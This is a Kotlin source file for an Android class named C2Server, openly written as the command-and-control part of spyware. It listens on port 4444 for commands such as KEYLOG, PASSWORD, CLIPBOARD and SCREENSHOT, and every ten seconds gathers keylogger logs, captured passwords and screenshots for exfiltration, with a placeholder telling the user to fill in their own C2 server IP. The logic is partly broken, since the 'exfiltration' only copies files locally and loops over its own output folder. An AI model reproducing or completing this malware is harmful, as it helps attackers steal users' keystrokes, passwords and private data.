package com.luiz.eightpt8

import android.content.Context
import android.os.Handler
import android.os.Looper
import java.io.File
import java.io.FileWriter
import java.net.ServerSocket
import java.net.Socket
import java.util.Timer
import java.util.TimerTask

class C2Server(private val context: Context) {
    private var serverSocket: ServerSocket? = null
    private var isRunning = false
    private var handler: Handler? = null
    private var timer: Timer? = null

    // C2 configuration
    private val c2ServerAddress = "192.168.1.100" // Replace with your C2 server IP
    private val c2ServerPort = 4444

    fun startC2() {
        isRunning = true
        handler = Handler(Looper.getMainLooper())
        
        // Start C2 server thread
        Thread {
            try {
                serverSocket = ServerSocket(c2ServerPort)
                while (isRunning) {
                    val clientSocket = serverSocket?.accept()
                    if (clientSocket != null) {
                        // Handle client connection
                        val inputStream = clientSocket.inputStream
                        val data = inputStream.readAllBytes()
                        processC2Data(data)
                        clientSocket.close()
                    }
                }
            } catch (e: Exception) {
                e.printStackTrace()
            }
        }.start()

        // Start periodic data exfiltration
        timer = Timer()
        timer?.scheduleAtFixedRate(object : TimerTask() {
            override fun run() {
                if (isRunning) {
                    exfiltrateData()
                }
            }
        }, 0, 10000) // Every 10 seconds
    }

    fun stopC2() {
        isRunning = false
        timer?.cancel()
        serverSocket?.close()
    }

    private fun processC2Data(data: ByteArray) {
        val command = String(data)
        when {
            command.contains("KEYLOG") -> {
                // Process keylogger data
                val keyLogFile = File(context.getExternalFilesDir(null), "keylog")
                keyLogFile.listFiles()?.forEach { file ->
                    exfiltrateFile(file)
                }
            }
            command.contains("PASSWORD") -> {
                // Process password sniffer data
                val passwordFile = File(context.getExternalFilesDir(null), "passwords")
                passwordFile.listFiles()?.forEach { file ->
                    exfiltrateFile(file)
                }
            }
            command.contains("CLIPBOARD") -> {
                // Process clipboard sniffer data
                val clipboardContent = ClipboardSniffer(context).getClipboardContent()
                if (clipboardContent != null) {
                    exfiltrateData("clipboard", clipboardContent)
                }
            }
            command.contains("SCREENSHOT") -> {
                // Process screenshot capture data
                val screenshotDir = File(context.getExternalFilesDir(null), "screenshots")
                screenshotDir.listFiles()?.forEach { file ->
                    exfiltrateFile(file)
                }
            }
            command.contains("EXFILTRATE") -> {
                // Process file exfiltration data
                val exfilDir = File(context.getExternalFilesDir(null), "exfiltrated")
                exfilDir.listFiles()?.forEach { file ->
                    exfiltrateFile(file)
                }
            }
        }
    }

    private fun exfiltrateData(type: String, data: String) {
        val logDir = File(context.getExternalFilesDir(null), "c2_logs")
        logDir.mkdirs()
        val logFile = File(logDir, "c2_${System.currentTimeMillis()}.txt")
        val writer = FileWriter(logFile, true)
        writer.write("[$type] $data\n")
        writer.close()
    }

    private fun exfiltrateFile(file: File) {
        val exfilDir = File(context.getExternalFilesDir(null), "exfiltrated")
        exfilDir.mkdirs()
        val destFile = File(exfilDir, "${file.name}_${System.currentTimeMillis()}")
        file.copyTo(destFile, overwrite = true)
    }

    private fun exfiltrateData() {
        // Exfiltrate all data to C2 server
        val keyLogFile = File(context.getExternalFilesDir(null), "keylog")
        keyLogFile.listFiles()?.forEach { file ->
            exfiltrateFile(file)
        }

        val passwordFile = File(context.getExternalFilesDir(null), "passwords")
        passwordFile.listFiles()?.forEach { file ->
            exfiltrateFile(file)
        }

        val screenshotDir = File(context.getExternalFilesDir(null), "screenshots")
        screenshotDir.listFiles()?.forEach { file ->
            exfiltrateFile(file)
        }

        val exfilDir = File(context.getExternalFilesDir(null), "exfiltrated")
        exfilDir.listFiles()?.forEach { file ->
            exfiltrateFile(file)
        }
    }
}
